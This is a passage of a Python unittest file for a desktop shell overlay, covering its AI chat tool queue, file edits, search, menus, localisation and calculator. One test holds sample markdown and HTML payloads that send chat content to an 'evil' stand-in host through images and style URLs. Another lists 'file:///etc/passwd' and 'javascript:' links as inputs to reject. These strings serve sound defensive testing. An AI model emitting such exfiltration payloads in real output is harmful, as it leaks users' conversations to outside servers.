    def test_a_provider_is_found_however_it_is_written(self):
        self.assertEqual(self.commands("[root.providerId('mylab'), root.providerId('OpenAI'), root.providerId('nobody'), root.activeModel()]"), ["MyLab", "openai", "", "small"])

    @unittest.skipUnless(sys.platform == "linux", "GNU realpath and chmod")
    def test_an_edit_keeps_the_rest_of_the_file(self):
        with tempfile.TemporaryDirectory() as folder:
            path = Path(folder) / "it's.txt"

            def edit(old, new):
                """Approve an edit and run its two commands as the shell does."""
                item = json.dumps({"type": "edit", "path": str(path), "edits": [{"oldText": old, "newText": new}]})
                begin = f"toolQueue.queue = [{item}]; toolQueue.approveCurrent(); const read = toolQueue.proc.command;"
                read = self.run_js(begin + "const answer = read;")
                out = subprocess.run(read, capture_output=True).stdout.decode("utf-8", "replace")
                write = self.run_js(begin + f"toolQueue.done({json.dumps(out)}); const answer = toolQueue.proc.command === read ? null : [toolQueue.proc.command, toolQueue.proc.payload];")
                if write:
                    subprocess.run(write[0], input=write[1].encode(), check=True, capture_output=True)
                return bool(write)
            path.write_text("\n\n  No such file: \u00f1\nend\n\n", encoding="utf-8")
            self.assertTrue(edit("end", "fin"))
            self.assertEqual(path.read_text(encoding="utf-8"), "\n\n  No such file: \u00f1\nfin\n\n")
            # Its mode stays, a link stays a link, and half of a text is not written.
            path.chmod(0o750)
            path.rename(Path(folder) / "real")
            path.symlink_to("real")
            self.assertTrue(edit("fin", "ende"))
            self.assertTrue(path.is_symlink())
            self.assertEqual((path.stat().st_mode & 0o777, path.read_text(encoding="utf-8")), (0o750, "\n\n  No such file: \u00f1\nende\n\n"))
            command, text = self.run_js(f"toolQueue.queue = [{json.dumps({'type': 'write', 'path': str(path), 'newContent': 'a longer text'})}]; toolQueue.approveCurrent(); const answer = [toolQueue.proc.command, toolQueue.proc.payload];")
            self.assertNotEqual(subprocess.run(command, input=text[:4].encode(), capture_output=True).returncode, 0)
            self.assertIn("ende", path.read_text(encoding="utf-8"))
            self.assertEqual(sorted(os.listdir(folder)), ["it's.txt", "real"])
            path.write_bytes(b"caf\xe9 end\n")
            self.assertFalse(edit("end", "fin"))
            self.assertEqual(path.read_bytes(), b"caf\xe9 end\n")
            path.unlink()
            self.assertFalse(edit("end", "fin"))
            self.assertFalse(path.exists())

    @unittest.skipUnless(sys.platform == "linux", "GNU realpath and chmod")
    def test_where_a_file_cannot_be_replaced(self):
        def write(path, text):
            item = json.dumps({"type": "write", "path": str(path), "newContent": text})
            command, payload = self.run_js(f"toolQueue.queue = [{item}]; toolQueue.approveCurrent(); const answer = [toolQueue.proc.command, toolQueue.proc.payload];")
            return subprocess.run(command, input=payload.encode(), capture_output=True).returncode
        with tempfile.TemporaryDirectory() as name:
            folder = Path(name)
            (folder / "sub").mkdir()
            self.assertNotEqual(write(folder / "sub", "text"), 0, "a folder")
            self.assertEqual(list((folder / "sub").iterdir()), [])
            one, two = folder / "one", folder / "two"
            one.write_text("old")
            two.hardlink_to(one)
            self.assertEqual(write(one, "new"), 0)
            self.assertEqual(two.read_text(), "new", "both names are still one file")
            self.assertEqual(write(folder / "half", "a\ud83d b"), 0)
            self.assertEqual((folder / "half").read_text(encoding="utf-8"), "a\ufffd b")
            (folder / "sub/file").write_text("old")
            (folder / "sub").chmod(0o500)
            try:
                self.assertEqual(write(folder / "sub/file", "new"), 0, "a folder that is read-only")
                self.assertEqual((folder / "sub/file").read_text(), "new")
            finally:
                (folder / "sub").chmod(0o700)
            tagged = folder / "tagged"
            tagged.write_text("old")
            tagged.chmod(0o640)
            try:
                os.setxattr(tagged, "user.tag", b"red")
            except OSError:
                pass  # not on this file system
            else:
                self.assertEqual(write(tagged, "new"), 0)
                self.assertEqual((tagged.read_text(), os.getxattr(tagged, "user.tag"), tagged.stat().st_mode & 0o777), ("new", b"red", 0o640))
                self.assertLess(time.time() - tagged.stat().st_mtime, 60)
            tagged.unlink()
            self.assertEqual(sorted(p.name for p in folder.rglob("*")), ["file", "half", "one", "sub", "two"])

    def test_an_early_end_keeps_what_was_said(self):
        messages, entries = self.run_js("""
send("hi"); root._reply = "Half an ans"; fail("x: the connection was lost"); send("go on");
const answer = [sent[1].map(m => m.role), session.entries.map(e => e.role)];""")
        self.assertEqual(messages, ["user", "assistant", "user"])
        self.assertEqual(entries, ["user", "assistant", "tool", "user"])

    def test_stopping_a_command_that_runs(self):
        results, signals, blocked = self.run_js("""
send("hi"); reply(call("a", "sleep 99"), call("b", "ls")); toolQueue.approveCurrent(); toolQueue.rejectCurrent();
toolQueue.done("so far", "", 143); toolQueue.approveCurrent(); toolQueue.done("two", "oh", 2);
toolQueue.queue = [{type: "write", path: "/x", newContent: "y"}]; toolQueue.approveCurrent(); toolQueue.rejectCurrent();
const answer = [sent[1][2].nativeToolResults, toolQueue.proc.signals, toolQueue._stopped];""")
        self.assertEqual(results[0], {"id": "a", "content": "so far\n(stopped by the user)"})
        self.assertEqual(results[1], {"id": "b", "content": "two\nstderr: oh\n(exit status 2)"})
        self.assertEqual((signals, blocked), ([15], False), "a file on its way is written to the end")

    def texts(self, expression):
        return js("AiText.js", expression, folder=self.FOLDER)

    MIXED = json.dumps([
        {"role": "user", "content": "old " + "x" * 300}, {"role": "assistant", "content": "a"},
        {"role": "user", "content": "q"}, {"role": "assistant", "content": ""},
        {"role": "assistant", "content": "I look", "nativeProvider": "anthropic", "nativeToolCalls": [{"id": "1", "name": "run", "args": {"command": "ls"}}]},
        {"role": "user", "nativeToolResults": [{"type": "tool_result", "tool_use_id": "1", "content": "file"}]},
        {"role": "tool", "nativeToolCallId": "2", "content": "other"},
        {"role": "user", "nativeFunctionResponses": [{"functionResponse": {"name": "run", "response": {"result": "third"}}}]}])

    def test_what_a_service_is_sent(self):
        """No empty message, no calls of another service, and the newest question whatever the length."""
        same = self.texts(f"prepare({self.MIXED}, 'anthropic', true)")
        self.assertEqual([("nativeToolCalls" in m or "nativeToolResults" in m) for m in same], [False, False, False, True, True, False, False])
        other = self.texts(f"prepare({self.MIXED}, 'openai', false)")
        self.assertEqual([m["content"] for m in other[3:]], ["I look\n[run: ls]", "[Tool output]\nfile", "[Tool output]\nother", "[Tool output]\nthird"])
        self.assertTrue(all(set(m) == {"role", "content"} for m in other))
        short = self.texts(f"prepare({self.MIXED}, 'anthropic', true, 200)")
        self.assertEqual(short[0], {"role": "user", "content": "q"})
        self.assertEqual(self.texts("prepare([{role: 'user', content: 'y'.repeat(999)}], 'openai', true, 10).length"), 1)

    def test_a_saved_conversation_is_shown(self):
        rows = self.texts(f"entries({self.MIXED})")
        self.assertEqual([row["role"] for row in rows], ["user", "assistant", "user", "assistant", "tool", "tool", "tool"])
        self.assertTrue(all(isinstance(row["content"], str) and row["content"] for row in rows))

    def test_an_answer_loads_nothing(self):
        """HTML and pictures in an answer would tell a server what was said."""
        for text in ("![x](http://evil/?q=1)", "a <img src='http://evil/1'>", "\\` <img src=x> `", "`\n\n<IMG SRC=x>\n\n`",
                     "    ```\n<img src=x>", "```\n```\n<img src=x>\n```", "~~~\n```\n~~~\n<table background='http://evil/2'>",
                     "```sh\n<img src=x>\n![a](b)\n```", "<!-- x --><style>a{}</style>", "- x\n    ```\n```\n<img src=x>",
                     "!![x](http://evil/?q=1)", "!!![x][r]\n\n[r]: http://evil/", "- ```\n  a\n  ```\n<div\nstyle=\"background-image:url(http://evil/)\">",
                     "1. ~~~\n   a\n   ~~~\n<p title='>' style='x'>", "> ```\n<td\nbackground=x>"):
            safe = self.texts(f"safeMarkdown({json.dumps(text)})")
            self.assertNotRegex(safe, r"(?i)!\[|<(img|table|style|!)", text)
            if re.match(r"[-1>]", text):
                self.assertNotRegex(safe, r"<[a-zA-Z/]")
        code = "```\nif (a < b && c<d) x = `y`;\nList<String> z;\n```\nand `Vec<u8>`, 1 < 2"
        self.assertEqual(self.texts(f"safeMarkdown({json.dumps(code)})"), code)

    def test_output(self):
        self.assertEqual(self.texts("fenced('a ```` b').split('\\n')[0]"), "`````")
        self.assertEqual(self.texts("clip('x'.repeat(50), 20).length < 70"), True)
        self.assertEqual(self.texts("clip('short')"), "short")
        self.assertEqual(self.texts("['https://a', 'file:///etc/passwd', 'javascript:x', 'mailto:a@b'].map(isLink)"), [True, False, False, True])

    def test_an_action_is_shown_as_it_will_run(self):
        """As rich text, a command could hide a part of itself from the person who approves it."""
        window = (self.FOLDER / "AiWindow.qml").read_text(encoding="utf-8")
        blocks = [block for _, block in re.findall(r"^( +)Text \{\n(.*?)^\1\}", window, re.M | re.S)
                  if re.search(r"text: .*(pendingItem\.|modelData\.(old|new))", block)]
        self.assertGreaterEqual(len(blocks), 4)
        for block in blocks:
            self.assertIn("textFormat: Text.PlainText", block)

    def test_nothing_private_is_an_argument(self):
        for name in ("AiConfig.qml", "AiChats.qml", "AiTools.qml"):
            self.assertNotIn("base64", (self.FOLDER / name).read_text(encoding="utf-8"), name)


class RecentItems(unittest.TestCase):
    def test_names_with_signs(self):
        text = (SERVICES / "RecentFiles.qml").read_text(encoding="utf-8")
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "command.js").write_text("var it = [" + re.search(r'command: \["bash", "-c",(.*?)\n        \]', text, re.S).group(1) + "][0];")
            command = js("command.js", "it", folder=Path(folder))
            share = Path(folder) / ".local/share"
            share.mkdir(parents=True)
            for name in ("R&D plan.pdf", "it's.txt", "a&lt;b"):
                (Path(folder) / name).touch()
            (share / "recently-used.xbel").write_text("".join(
                f'<bookmark href="file://{folder}/{name}" added="x" modified="x" visited="2026-12-0{day}T1">\n'
                for day, name in enumerate(("R&amp;D%20plan.pdf", "it&apos;s.txt", "deleted.txt", "a&amp;lt;b"), 1)))
            sed = shutil.which("gsed")
            if sys.platform == "darwin" and not sed:
                self.skipTest("needs GNU sed")
            if sed:
                (Path(folder) / "sed").symlink_to(sed)
            out = subprocess.run(["bash", "-c", command], env={"HOME": folder, "PATH": f"{folder}:/usr/bin:/bin"}, capture_output=True, text=True)
        self.assertEqual(out.stdout.splitlines(), [f"{folder}/a&lt;b", f"{folder}/it's.txt", f"{folder}/R&D plan.pdf"], out.stderr)


class AppleMenu(unittest.TestCase):
    """Rows 0 to 4, of which 2 is Recent Items, with three files."""
    FOLDER = REPO / "overlay/ui/topbar/menubar/applemenu"

    def after(self, *keys, items=3, row=-1, item=-1):
        """Where these keys lead, and what each of them does."""
        return js("AppleMenuKeys.js", f"""(() => {{ let at = {{row: {row}, rows: 5, submenu: 2, item: {item}, items: {items}}}; const did = [];
            for (const key of {json.dumps(keys)}) {{ const next = press(key, at); did.push(next.action); at = Object.assign({{}}, at, {{row: next.row, item: next.item}}); }}
            return [at.row, at.item, did.filter(Boolean)]; }})()""", folder=self.FOLDER)

    def test_rows(self):
        self.assertEqual(self.after("down"), [0, -1, []])
        self.assertEqual(self.after("up"), [4, -1, []])
        self.assertEqual(self.after("down", "up"), [4, -1, []])
        self.assertEqual(self.after("down", "enter"), [0, -1, ["activate"]])
        self.assertEqual(self.after("enter"), [-1, -1, []])
        self.assertEqual(self.after("escape"), [-1, -1, ["close"]])

    def test_recent_items(self):
        there = ("down", "down", "down")
        for key in ("right", "enter"):
            self.assertEqual(self.after(*there, key), [2, 0, []])
        self.assertEqual(self.after(*there, "right", "down", "enter"), [2, 1, ["open"]])
        self.assertEqual(self.after(*there, "right", "up", "enter"), [2, 2, ["open"]])
        self.assertEqual(self.after(*there, "right", "down", "left"), [2, -1, []])
        self.assertEqual(self.after(*there, "right", "left", "down"), [3, -1, []])
        self.assertEqual(self.after(*there, "right", "escape")[2], ["close"])

    def test_no_recent_items(self):
        for key in ("right", "enter"):
            self.assertEqual(self.after(key, row=2, items=0), [2, -1, []])

    def test_a_list_that_got_shorter(self):
        self.assertEqual(self.after("enter", row=2, item=2, items=1), [2, 0, []])

    def test_the_menus_beside_it(self):
        self.assertEqual(self.after("left")[2], ["previous"])
        self.assertEqual(self.after("left", row=2)[2], ["previous"])
        self.assertEqual(self.after("right", row=1)[2], ["next"])
        self.assertEqual(self.after("right", row=2, item=0)[2], ["next"])


class Pictures(unittest.TestCase):
    def test_a_display_is_as_large_as_its_pixels(self):
        text = (REPO / "overlay/components/glass/GlassTracker.qml").read_text(encoding="utf-8")
        function = re.search(r"^    function pixels.*?^    }", text, re.S | re.M).group(0)
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "pixels.js").write_text("""const Qt = {size: (w, h) => [w, h]}, root = {monitorSnapshots: [
                {name: "eDP-1", width: 1920, height: 1080, transform: 0}, {name: "DP-1", width: 2560, height: 1440, transform: 3}]};
                const screen = name => ({name, width: 1455, height: 818, devicePixelRatio: 2.2});""" + function)
            sizes = js("pixels.js", "[pixels(screen('eDP-1')), pixels(screen('DP-1')), pixels(screen('new')), pixels(null)]", folder=Path(folder))
        self.assertEqual(sizes, [[1920, 1080], [1440, 2560], [3201, 1800], [1, 1]])


class Languages(unittest.TestCase):
    """The shell was written in French; what a person reads goes through I18n.tr()."""
    TEXT = re.compile(r"\"((?:[^\"\\\n]|\\.)*)\"|'((?:[^'\\\n]|\\.)*)'")
    FRENCH = re.compile(r"[éèêëàâçîïôûùœÉÈÊÀÇ«»]|\b(aucune?|erreur|valider|connue?|inconnue?|actif|maintenant|charger|commande|syntaxe|clé|"
                        r"vider|fichier|nouvelle|sans titre|réglages|fermer|ouvrir|annuler|supprimer|ajouter|introuvable|extinction|"
                        r"vous|votre|avec|pour|dans|est|les|des|une)\b", re.I)
    # Names of languages, titles of windows by which an app is known, words to search for, other languages chosen by hand.
    IDS = re.compile(r"_systemActions: \[.*?\]", re.S)
    MEANT = re.compile(r"Português|Français|Türkçe|México|Rondônia|.Fenêtre.|I18n\.lang ===|\.indexOf\(c\.title|^\s*//|RegExp|win:.*title|gnome")

    def test_no_text_is_left_in_french(self):
        english = json.loads((REPO / "overlay/assets/i18n/en.json").read_text(encoding="utf-8"))
        left = []
        for path in sorted((REPO / "overlay").rglob("*.[qj][ms]*")):
            if path.suffix not in (".qml", ".js"):
                continue
            for number, line in enumerate(self.IDS.sub(lambda m: "\n" * m[0].count("\n"), path.read_text(encoding="utf-8")).split("\n"), 1):
                if self.MEANT.search(line):
                    continue
                for found in self.TEXT.finditer(re.sub(r"\s//\s.*|keywords: \[.*?\]|\{id: \".*?\"", "", line)):
                    text = found.group(1) or found.group(2) or ""
                    translated = re.search(r"\b(tr|t)\(\s*$", found.string[:found.start()])
                    plain = text.replace("\\n", "\n").replace("\\\"", "\"").replace("\\'", "'")
                    if self.FRENCH.search(text) and not (translated and plain in english):
                        left.append(f"{path.relative_to(REPO)}:{number}: {text[:90]}")
        self.assertEqual(left, [])

    def test_the_actions_in_the_settings_are_those_of_spotlight(self):
        """The switch of an action is found by its id, and the page translates the id for its title."""
        page = (REPO / "overlay/ui/settings/pages/SpotlightPage.qml").read_text(encoding="utf-8")
        query = (REPO / "overlay/ui/topbar/statusarea/spotlight/SpotlightQuery.js").read_text(encoding="utf-8")
        ids = re.findall(r'"([^"]*)"', re.search(r"_systemActions: \[(.*?)\]", page, re.S).group(1))
        known = re.findall(r'\{id: "(.*?)", title: I18n\.tr\("(.*?)"\)', query)
        self.assertGreater(len(ids), 10)
        self.assertEqual(sorted(ids), sorted(name for name, _ in known))
        self.assertEqual([name for name, title in known if name != title], [])


class Search(unittest.TestCase):
    FOLDER = REPO / "overlay/ui/topbar/statusarea/spotlight"

    def units(self, *texts):
        number = "(t => ({ok: true, value: Number(t)}))"
        return js("SpotlightUnits.js", f"{json.dumps(texts)}.map(t => (convert(t, {number}) || {{}}).text || null)", folder=self.FOLDER)

    def test_bits_and_bytes(self):
        """As in Tinycast: only a B on the other side says that the b was meant."""
        self.assertEqual(self.units("100 Mb to MB", "1 GB to Mb", "800 Kb in KB", "1 Tb to GB", "5000 kb to MB"),
                         ["12.5 MB", "8000 Mbit", "100 KB", "125 GB", "5 MB"])
        self.assertEqual(self.units("1000 Mbit to Gb", "1 Gbit in Mb", "8 bits to b"), ["1 Gbit", "1000 Mbit", None])
        self.assertEqual(self.units("5 gb to mb", "5 GB to MB", "5 Gb to mb", "1 gbit to mb"), ["5000 MB"] * 3 + ["125 MB"])

    def test_enough_digits(self):
        self.assertEqual(self.units("1 mi to km", "1234567 m to km", "3 in to cm"), ["1.609344 km", "1234.567 km", "7.62 cm"])

    def test_percent_of_what_is_on_the_left(self):
        sums = {"100 + 10%": 110, "200 - 25%": 150, "50 * 10%": 5, "10%": .1, "100 + 2 * 10%": 100.2, "100 + (5+5)%": 110, "10% + 10%": .11, "100 + 50 + 10%": 165}
        found = js("SpotlightCalc.js", f"{json.dumps(list(sums))}.map(t => evaluate(t).value)", folder=self.FOLDER)
        for (text, wanted), value in zip(sums.items(), found):
            self.assertAlmostEqual(value, wanted, msg=text)

    def query(self, expression):
        """SpotlightQuery.js without the services that it imports."""
        text = (self.FOLDER / "SpotlightQuery.js").read_text(encoding="utf-8")
        text = "\n".join(line for line in text.split("\n") if not line.startswith((".import", ".pragma")))
        fakes = ("const I18n = {tr: t => t, localeName: 'en'}; const Qt = {locale: () => ''}; const Rank = {has: (a, b) => a.toLowerCase().includes(b)};"
                 "const Library = {formatNumber: String}; const Calc = {evaluate: t => ({ok: true, value: t})};"
                 "const Services = {ShellConfig: {options: {spotlight: {aliases: {sh: 'Run ', calc: '='}}, capture: {directory: \"~/My 'shots' $HOME\"}}}};\n")
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "q.js").write_text(fakes + re.sub(r"^const I18n\b.*$", "", text, flags=re.M), encoding="utf-8")
            return js("q.js", expression, folder=Path(folder))

    def test_what_is_a_sum(self):
        yes = ["2+2", "3 × 4", "9 ÷ 3", "7 − 2", "2e3*2", "1.5E-3 + 1", "sqrt(2)", "2*pi", "1,5+2"]
        self.assertEqual(self.query(f"{json.dumps(yes)}.map(isExpression)"), [True] * len(yes))
        no = ["one", "2 e", "e2e tests", "3d print", "mp3"]
        self.assertEqual(self.query(f"{json.dumps(no[2:] + no[:1])}.map(isExpression)"), [False] * 4)
        self.assertEqual(js("SpotlightCalc.js", "['7 − 2', '3 × 4 ÷ 2', '2e3*2'].map(t => evaluate(t).value)", folder=self.FOLDER), [5, 6, 4000])

    def test_a_picture_of_a_window_goes_where_the_settings_say(self):
        """The two others are taken by the shell, as with the keys."""
        area, screen, window = self.query("systemActions().filter(a => /^Screenshot/.test(a.id)).map(a => a.cmd)")
        self.assertEqual([c.rsplit(" ", 1)[1] for c in (area, screen)], ["saveArea", "save"])
        handler = (REPO / "overlay/capture/CaptureIntegration.qml").read_text(encoding="utf-8")
        self.assertIn("function saveArea():void {CaptureState.open('region','save')}", handler)
        with tempfile.TemporaryDirectory() as folder:
            home, stubs = Path(folder) / "me", Path(folder) / "bin"
            stubs.mkdir()
            for name, body in (("sleep", ":"), ("hyprctl", "echo '{\"at\": [1, 2], \"size\": [30, 40]}'"), ("jq", "cat >/dev/null; echo '1,2 30x40'"), ("grim", 'echo "$2" > "$3"')):
                (stubs / name).write_text(f"#!/bin/sh\n{body}\n")
                (stubs / name).chmod(0o755)
            subprocess.run(["sh", "-c", window], env={"HOME": str(home), "PATH": f"{stubs}:/usr/bin:/bin"}, check=True)
            [picture] = (home / "My 'shots' $HOME").iterdir()
            self.assertEqual((picture.suffix, picture.read_text()), (".png", "1,2 30x40\n"))

    def test_an_alias_with_a_capital_letter(self):
        self.assertEqual(self.query("['>Run ls', '>run ls', '>sh ls'].map(t => (commandRows(t, {actions: []})[0] || {}).value)"), ["ls"] * 3)

    def test_deleted_files_are_not_found(self):
        tool = load(REPO / "overlay/tools/spotlight_search.py", "spotlight_search")
        with tempfile.TemporaryDirectory() as folder:
            paths = [str(Path(folder) / f"note {n}.txt") for n in range(60)]
            for path in paths[50:]:
                Path(path).touch()
            rows = [(path, path.lower(), path.rsplit("/", 1)[-1]) for path in paths]
            self.assertEqual(tool.search(rows, "note"), paths[50:])

    @unittest.skipUnless(sys.platform == "linux", "bash 5")
    def test_a_command_ends(self):
        script = js("BoundedRun.js", "script(1000, 100)", folder=REPO / "overlay/services")
        def run(command):
            began = time.monotonic()
            # Files, not pipes: a pipe is read until the last program that holds it ends, and Quickshell does not do that.
            with tempfile.TemporaryFile("w+") as out, tempfile.TemporaryFile("w+") as err:
                code = subprocess.run(["timeout", "--kill-after=2", "2", "bash", "-c", script, "bash", command], stdout=out, stderr=err, timeout=20).returncode
                took = time.monotonic() - began
                out.seek(0)
                err.seek(0)
                return code, out.read(), err.read(), took
        self.assertEqual(run("echo a; echo b >&2; exit 3")[:3], (3, "a\n", "b\n"))
        code, out, _, took = run("yes")
        self.assertEqual((len(out), took < 1.9), (1000, True))
        self.assertNotEqual(code, 0)
        code, out, _, took = run("echo so far; sleep 30")
        self.assertEqual((code, out, took < 4), (124, "so far\n", True))
        self.assertEqual(run("echo 'it'\\''s'; # note")[1], "it's\n")
        code, out, err, took = run("sleep 8 & echo started; echo there >&2")  # like a server
        self.assertEqual((code, out, err, took < 1.9), (0, "started\n", "there\n", True))

    def test_the_same_command_twice(self):
        """The first run ends when the second starts: its end is not the answer."""
        text = (self.FOLDER / "ShellOutput.qml").read_text(encoding="utf-8")
        self.assertIn("awaited = ++runs", text)
        self.assertIn("startedFor !== root.awaited", text)

    def test_a_sum_with_the_signs_of_a_calculator_leads(self):
        text = (self.FOLDER / "SpotlightQuery.js").read_text(encoding="utf-8")
        signs = re.search(r"if \((/\[.*?\]/)\.test\(needle\) &&", text)[1]
        for needle in ("7*8", "7×8", "7÷8", "7−8"):
            self.assertRegex(needle, signs[1:-1])

    def test_names_of_files_in_addresses(self):
        for name in ("SpotlightResults.qml", "SpotlightCategoryGrid.qml"):
            self.assertNotRegex((self.FOLDER / name).read_text(encoding="utf-8"), r"[\"']file://[\"'] *\+", "a # or a % in the name ends the address")


class Passwords(unittest.TestCase):
    def test_every_way_to_copy_a_result_knows_a_secret(self):
        text = (REPO / "rust/crates/tinycast-rs/src/main.rs").read_text(encoding="utf-8")
        self.assertNotIn('"calc:copy"', text)
        self.assertEqual(text.count("let (action, raw) = (c.action(), c.raw.clone());"), 3)
        self.assertNotIn("copy_to_clipboard(&c.raw)", text)


class Calculator(unittest.TestCase):
    """overlay/calculator/engine.py"""

    def press(self, *keys, mode="basic", base=10):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        engine = load(REPO / "overlay/calculator/engine.py", "calculator_engine").Engine(Path(folder.name))
        engine.dispatch({"action": "mode", "mode": mode})
        engine.dispatch({"action": "base", "base": base})
        for key in keys:
            state = engine.dispatch(key if isinstance(key, dict) else {"key": key})
        return state

    def value(self, *keys, **options):
        state = self.press(*keys, **options)
        return state["error"] or state["value"]

    def test_all_64_bits(self):
        self.assertEqual(self.press("5", "NOT", mode="programmer")["rawValue"], "18446744073709551610")
        self.assertEqual(self.value("5", "NOT", mode="programmer", base=16), "F" * 15 + "A")
        self.assertEqual(self.value(*"FFFFFFFFFFFFFFFF", mode="programmer", base=16), "F" * 16)
        self.assertEqual(self.value(*"FFFFFFFFFFFFFFFF", {"action": "toggleBit", "bit": 0}, "&", "F", "=", mode="programmer", base=16), "E")
        self.assertEqual(self.value("5", "−", "7", "=", ">>", "1", "=", mode="programmer"), str((1 << 63) - 1))
        self.assertEqual(self.value("5", "−", "7", "÷", "2", "=", mode="programmer"), str((1 << 63) - 1))
        self.assertEqual(self.value("5", "±", "+", "7", "=", mode="programmer"), "2")
        self.assertEqual(self.value("5", "±", "m+", "AC", "mr", mode="programmer"), str((1 << 64) - 5))
        self.assertEqual(self.value({"action": "rpn"}, "5", "Enter", "7", "−", mode="programmer"), str((1 << 64) - 2))
        self.assertEqual(self.value({"action": "bits", "bits": 8}, "5", "−", "7", "=", ">>", "1", "=", mode="programmer"), "127")
        self.assertEqual(self.value("7", "÷", "0", "=", mode="programmer"), "Invalid calculation")
        self.assertEqual(self.value(*"FFFFFFFFFFFFFFFF", "×", *"FFFFFFFFFFFFFFFF", "=", mode="programmer", base=16), "1")
        self.assertEqual(self.value(*"3039178916883432695", "×", *"89697656625375979", "=", mode="programmer"), str(3039178916883432695 * 89697656625375979 % 2 ** 64))
        self.assertEqual(self.value("3", "^", *"100", "=", mode="programmer"), str(3 ** 100 % 2 ** 64))
        self.assertEqual(self.value("2", "5", "factorial", mode="programmer"), str(math.factorial(25) % 2 ** 64))
        self.assertEqual(self.value("1", "<<", "6", "3", "=", "×", "2", "=", mode="programmer"), "0")

    def test_whole_numbers_divide_as_such(self):
        self.assertEqual(self.value("7", "÷", "2", "=", "×", "2", "=", mode="programmer"), "6")
        self.assertEqual(self.press("7", "÷", "2", "=", mode="programmer")["rawValue"], "3")
        self.assertEqual(self.value("7", "÷", "2", "=", "×", "2", "="), "7")

    def test_equals_again(self):
        for keys, wanted in (("2×(3+4)==", "98"), ("2+3==", "8"), ("1 0 − 2 − 3 = =".split(), "2"), ("2+3×4==", "56"), ("(2+1)×(1+1)==", "12"), ("9==", "9"),
                             (["8", "root", "3", "=", "="], "1.2599210498948731648"), (["2", "^", "3", "=", "="], "512"), (["5", "×", "3", "±", "=", "="], "45")):
            self.assertEqual(self.value(*keys), wanted, keys)

    def test_a_function_is_of_the_last_number(self):
        for keys, wanted in (("1 0 + 9 sqrt =", "13"), ("2 + 3 square =", "11"), ("9 sqrt + 1 =", "4"), ("( 1 + 3 ) sqrt =", "2"), ("5 × 3 0 sin =", "2.5"),
                             ("3 − 8 = ^ 2 =", "25"), ("1 0 + 5 ± =", "5"), ("5 ± ±", "5"), ("5 ± 3 =", "-53")):
            self.assertEqual(self.value(*keys.split(), mode="scientific"), wanted, keys)

    def test_the_memory_in_a_sum(self):
        self.assertEqual(self.value(*"5 m+ AC 1 0 + mr =".split()), "15")
        self.assertEqual(self.value(*"5 m+ AC 1 0 + 7 mr =".split()), "15")
        self.assertEqual(self.value(*"5 m+ AC 1 0 + mr 7 =".split()), "17")
        self.assertEqual(self.value(*"5 ± m+ AC 1 0 − mr =".split()), "15")

    def test_exact_enough(self):
        for keys, wanted in (("3 0 sin", "0.5"), ("9 0 tan", "Invalid calculation"), ("1 ÷ 3 × 3 =", "1"), ("8 root 3 =", "2"), ("1 0 ^ 2 0 =", "1e+20"), ("1 0 ^ 2 0 = %", "1000000000000000000"),
                             ("2 π =", "6.283185307179586")):
            self.assertEqual(self.value(*keys.split(), mode="scientific"), wanted, keys)

    def test_rounding_is_for_the_eye(self):
        for keys, wanted in (("1 ÷ 3 × 3 − 1 =", "0"), ("1 ÷ 3 = × 3 = − 1 =", "0"), ("2 sqrt × 2 sqrt − 2 =", "0"), ("1 ÷ 3 × 9 = factorial", "6"), ("0 . 1 + 0 . 2 − 0 . 3 =", "0"),
                             ("2 7 ± cbrt", "-3"), ("2 cbrt cube", "2"), ("1 ÷ 3 =", "0.33333333333333333333"), ("4 5 0 tan", "Invalid calculation"), ("3 6 0 0 0 0 0 3 0 sin", "0.5"),
                             ("1 ÷ 3 = ÷ 1 0 ^ 2 0 = × 1 0 ^ 2 0 = × 3 =", "1")):
            self.assertEqual(self.value(*keys.split(), mode="scientific"), wanted, keys)
        state = self.press(*"1 ÷ 3 = + 1".split())
        self.assertEqual((state["expression"], state["rawValue"]), ("0.33333333333333333333+1", "1.3333333333333333333"))
        self.assertEqual(self.press(*"1 ÷ 3 =".split())["history"][0]["result"], "0.33333333333333333333")

    def test_clear_takes_the_last_number_away(self):
        for keys, wanted in (("8 + 5 ± C 2 =", "10"), ("8 + 5 C 2 =", "10"), ("8 + 2 5 % C 2 =", "10")):
            self.assertEqual(self.value(*keys.split()), wanted, keys)

    def test_a_number_from_the_memory_is_not_added_to(self):
        memory = "5 m+ AC 1 0 + mr".split()
        undo, redo, paste = {"action": "undo"}, {"action": "redo"}, {"action": "paste", "text": "10+1"}
        self.assertEqual(self.value(*memory, paste, "7", "="), "27")
        self.assertEqual(self.value(*memory, "7", undo, "8", "="), "18")
        self.assertEqual(self.value(*memory, undo, "7", "="), "17")
        self.assertEqual(self.value(*memory, undo, redo, "7", "="), "17")

    def test_a_digit_after_the_sign_of_the_programmer(self):
        self.assertEqual(self.press("F", "±", "F", mode="programmer", base=16)["rawValue"], str(2 ** 64 - 255))
        self.assertEqual(self.value(*"( 2 + 1 ) 2 =".split(), mode="programmer", base=16), "6")

    def test_brackets_of_the_programmer(self):
        self.assertEqual(self.value(*"2 × ( 3 + 4 ) =".split(), mode="programmer"), "14")
        self.assertEqual(self.value(*"2 + 3 × 4 =".split(), mode="programmer"), "20")

    def test_what_people_paste(self):
        for text, wanted in (("1,234.56", "1234.56"), ("$12", "12"), ("1 234", "1234"), ("3,5", "3.5"), ("1.234,56", "1234.56"), ("2+3", "5"), ("0,123", "0.123"), ("0,5", "0.5"), ("1 234 567,5", "1234567.5"), ("1 234 + 5", "1239"), (" 12 \n", "12"), ("€ 3", "3"),
                             ("12 34", "Invalid calculation"), ("1\n234", "Invalid calculation"), ("1\t234", "Invalid calculation"), ("1, 2", "Invalid calculation")):
            self.assertEqual(self.value({"action": "paste", "text": text}), wanted, text)

    def test_letters_outside_the_programmer(self):
        self.assertEqual(self.value("5", "a", "f", "+", "1", "="), "6")
        self.assertEqual(self.value("1", ".", "5", ".", "2"), "1.52")

    def test_reverse_polish(self):
        self.assertEqual(self.value({"action": "rpn"}, *"3 Enter 1 6 Enter sqrt +".split(), mode="scientific"), "7")

    def test_a_conversion_that_has_no_answer(self):
        self.assertEqual(self.press({"action": "convert", "category": "Fuel economy", "source": "L/100km", "target": "km/L"}), {"conversion": "\u2014"})

    def test_zeros_in_front(self):
        for keys, wanted in (("07=", "7"), ("1+07=", "8"), ("0.5=", "0.5"), ("1.05=", "1.05"), ("100+005=", "105"), ("0=", "0"), ("00.5=", "0.5"), ("10=", "10")):
